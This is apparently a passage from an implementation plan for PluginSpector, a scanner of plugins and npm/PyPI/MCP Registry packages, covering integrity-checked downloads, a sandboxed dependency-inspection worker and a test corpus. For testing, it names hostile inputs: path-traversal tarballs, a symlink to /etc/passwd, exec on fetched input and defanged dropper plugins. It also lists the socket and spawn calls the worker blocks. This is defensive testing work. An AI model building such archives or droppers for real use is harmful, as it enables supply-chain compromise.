  - `@dataclass PackageRef: ecosystem: Literal["npm", "PyPI"]; name: str; version: str | None`; `parse_package_spec(spec: str) -> PackageRef | None` for `npm:<name>[@<version>]` and `pypi:<name>[==<version>]`.
  - `fetch_package(ref: PackageRef, dest: Path, limits: IngestLimits, opener: Opener | None = None) -> Provenance` — npm: `GET https://registry.npmjs.org/<name>` (scoped names URL-encoded), version = given or `dist-tags.latest`, download `dist.tarball`, verify `dist.integrity` (sha512 SRI) else `dist.shasum` (sha1); PyPI: `GET https://pypi.org/pypi/<name>/<version>/json` (or `/json` for latest), prefer the sdist, else a `py3-none-any` wheel, verify `digests.sha256`. Download capped at `limits.max_total_bytes`; mismatch → `IngestError("integrity check failed for …")`. The archive is extracted with `extract_archive`; npm's `package/` prefix becomes the root. `Provenance(kind="package", source="npm:<name>@<version>", sha=<digest>)` — add `"package"` to `Provenance.kind`.
  - `ingest_target` requires `online`: `npm:`/`pypi:` without `--online` → `IngestError("npm: and pypi: targets need --online")`.

- [ ] **Step 1: Write the failing tests** (fake opener serving metadata and a small tarball built in the test): `test_npm_spec_fetch_and_extract`, `test_pypi_prefers_sdist`, `test_integrity_mismatch_refused`, `test_package_target_needs_online`, `test_marketplace_npm_source_followed`.
- [ ] **Step 2–4:** run (FAIL), implement, run (PASS), checkpoint.
- [ ] **Step 5: Commit** `Scan npm and PyPI packages as targets`.

### Task 11: `--inspect-dependencies` in an isolated worker, SU8

**Files:**
- Create: `python/src/pluginspector/ingest/isolate.py`, `shared/sandbox/macos.sb`
- Modify: `cli.py` (hidden command `_inspect-worker`), `scan.py`, `analyzers/supply_chain.py` (SU8), catalog (SU8 active)
- Test: `python/tests/ingest/test_isolate.py`, fixtures `SU8/{positive,negative}`

**Interfaces:**
- Consumes: `fetch_package` (Task 10), `Collected` (Task 3), the analyzer list.
- Produces:
  - Flow: the parent picks pinned registry dependencies (lockfile versions first; at most 200, then issue `inspect_limit`), downloads each with `fetch_package` into `<work>/deps/<n>/archive` (network happens only here, in the parent), then starts **one** worker: `[sys.executable, "-I", "-m", "pluginspector", "_inspect-worker"]` (frozen: `[sys.executable, "_inspect-worker"]`), on macOS prefixed with `sandbox-exec -f shared/sandbox/macos.sb`. JSON on stdin: `{"packages": [{"key", "archive", "dest"}], "limits": {...}}`; JSON on stdout: `{"isolation": "...", "results": {key: {"findings": [...], "issues": [...]}}}`. Worker timeout 300 s.
  - In the worker, before reading any archive: `sys.addaudithook` that raises on `socket.*`, `subprocess.Popen`, `os.system`, `os.exec*`, `os.posix_spawn`, `os.fork`, `ctypes.dlopen`; on Linux additionally `os.unshare(os.CLONE_NEWUSER | os.CLONE_NEWNET)` when permitted. `isolation` is `"netns+audit"`, `"sandbox-exec+audit"` or `"audit"`; it goes into each dependency's report entry and, when only `"audit"`, a completeness issue `isolation_reduced` (not a failure gate by itself).
  - The worker extracts each archive with `extract_archive`, runs the code, secrets and signature analyzers on the unpacked tree, and returns their findings. The parent turns each into SU8: severity of the inner finding, message `"<name>@<version>: <inner rule id> <inner message>"`, location `"<declared_in>"`, evidence `"<path inside package>: <inner evidence>"`.
- [ ] **Step 1: Write the failing tests:**
  - `test_worker_cannot_open_socket` (exit criterion): start the worker with a debug request `{"probe": "socket"}` that makes it try `socket.create_connection(("127.0.0.1", 9))` after the guards → result `{"probe": "blocked"}`.
  - `test_worker_cannot_spawn`: probe `subprocess` → blocked.
  - `test_hostile_tarball_refused`: tarballs with a `../x` member, an absolute member, a symlink to `/etc/passwd`, and a 1 GiB-sparse member over the cap → issues, no file outside `dest`.
  - `test_su8_from_dependency_code`: a fake-fetched package whose `index.js` has `child_process.exec(` on fetched input (Plan 2 CA rule) → SU8 with the inner rule id in the message.
  - `test_inspect_requires_fetch_not_install`: no `npm`/`pip` executable is ever looked up (patch `shutil.which` to fail if called with them).
- [ ] **Step 2–4:** run (FAIL), implement, run (PASS), checkpoint. Update the Plan 2 test `test_no_subprocess_for_local_scan` to keep asserting no subprocess when `--inspect-dependencies` is off.
- [ ] **Step 5: Commit** `Inspect dependency packages in an isolated worker; add SU8`.

### Task 12: MCP Registry targets

**Files:**
- Create: `python/src/pluginspector/ingest/registry.py`
- Modify: `ingest/target.py` / `scan.py` (`registry:` specs), `docs/cli.md`
- Test: `python/tests/ingest/test_registry.py`, data `python/tests/data/registry/snapshot.json`

**Interfaces:**
- Produces:
  - `registry:<path>.json` — a snapshot file: either the API's `{"servers": [{"server": {...}, "_meta": {...}}]}` or a list of `server.json` objects. `registry:<server-name>` (contains `/`, e.g. `io.github.owner/name`) — `GET https://registry.modelcontextprotocol.io/v0/servers?search=<name>`, exact name match, latest version; needs `--online`.
  - `server_to_tree(server: dict, dest: Path) -> None` writes a portable plugin: `plugin.json` (`$schema` portable, `name` = server name with `/` → `__`, `version`, `description`, `repository`), `mcp.json` with one server per `packages[]` entry (npm → `npx -y <id>@<version>`, pypi → `uvx <id>==<version>`, oci → `docker run -i --rm <id>:<version>`, plus `runtimeArguments`/`packageArguments` values and `environmentVariables` names with empty values) and per `remotes[]` entry (`url`, `headers` names), and `server.json` (the original). Each server becomes one plugin report with provenance `kind="registry"` (add to `Provenance.kind`), `source="registry:<name>@<version>"`.
  - `--previous` comparison for registry snapshots is left to Plan 5 (it needs the UP rules); recorded as a ruling.
- [ ] **Step 1: Write the failing tests:** `test_snapshot_api_shape_and_list_shape`, `test_server_to_tree_npm_pypi_oci_remote` (MC1 does not fire for pinned versions; MC2 fires for an `http://` remote to a non-loopback `.invalid` host), `test_named_lookup_exact_match` (fake opener), `test_registry_name_needs_online`.
- [ ] **Step 2–4:** run (FAIL), implement, run (PASS), checkpoint.
- [ ] **Step 5: Commit** `Scan MCP Registry snapshots and servers`.

### Task 13: Corpus, docs, roadmap

**Files:**
- Modify: `python/tests/corpus/synthetic/` (new attack plugins), `docs/cli.md`, `docs/limitations.md`, `docs/getting-started.md`, `README.md`, `CHANGELOG.md` (0.2.0 section), version bump to 0.2.0 in Python, npm and docs pins, roadmap status table (Plan 3 → written), `docs/architecture.md` (deps package, worker)
- Test: existing corpus tests, `scripts/precision_report.py`

- [ ] **Step 1: Add synthetic plugins** (defanged) and their expected findings: `typosquat-mcp-dependency` (SU2 high), `redirected-registry` (SU4 high), `postinstall-dropper` (SU5 high + SG1), `vulnerable-lockfile` (SU1 high with `--osv-db tests/data/osv`), `impostor-marketplace` (MK4 high), `app-id-swap` (AP1 medium). Run the synthetic corpus test — Expected: 100% detected at the expected severity.
- [ ] **Step 2: Benign corpus precision.** `make corpus && make precision`: no new rule may push a plugin of the public marketplaces to DO NOT INSTALL; SU2/SU3/SU7/MK1/MK2 findings on the official corpus are reviewed one by one, and any rule below the Plan 2 precision bar ships at LOW (catalog severity change + ruling). Expected: `< 5%` DO NOT INSTALL without a confirmed issue, as before.
- [ ] **Step 3: Docs and version.** CLI reference for `--online`, `--osv-db`, `--inspect-dependencies`, `npm:`/`pypi:`/`registry:` targets, `PLUGINSPECTOR_SIGNATURES_DIR`; limitations (Windows worker isolation is audit-hook only; OSV needs `--online` or a snapshot); changelog; version 0.2.0 everywhere `test_versions` checks.
- [ ] **Step 4: Run** the checkpoint plus `make ts-test` — Expected: all green.
- [ ] **Step 5: Commit** `PluginSpector 0.2.0: supply chain`; push `supply-chain`, open the PR, merge when the required checks pass.

---

## Self-review notes

- Spec coverage: OSV online + snapshot (Tasks 5–6), typosquats (4), unpinned runners (already MC1/HK2 in Plan 2; launched packages now also get OSV and SU2, Task 3), MK/AP (8–9), YARA (7), `--inspect-dependencies` + isolation (10–11), MCP Registry snapshots and named lookups (12), install scripts and source redirection (4). `--previous` for registry snapshots moves to Plan 5 with the UP rules.
- Exit criteria: offline flagging (Task 5 `test_offline_flags_lodash_4_17_20`, Task 6 `test_scan_osv_db_flags_su1`), online flagging (Task 6 `test_scan_online_live`, network-marked, run once), isolation (Task 11 `test_worker_cannot_open_socket`).
- Names used across tasks: `Dependency`, `Dependency.key`, `Collected`, `RegistryOverride`, `Vulnerability`, `DependencyReport`, `OsvSource`, `OfflineOsv`, `OnlineOsv`, `Opener`, `PackageRef`, `fetch_package`, `ctx.dependencies`, `ctx.vulnerabilities`.
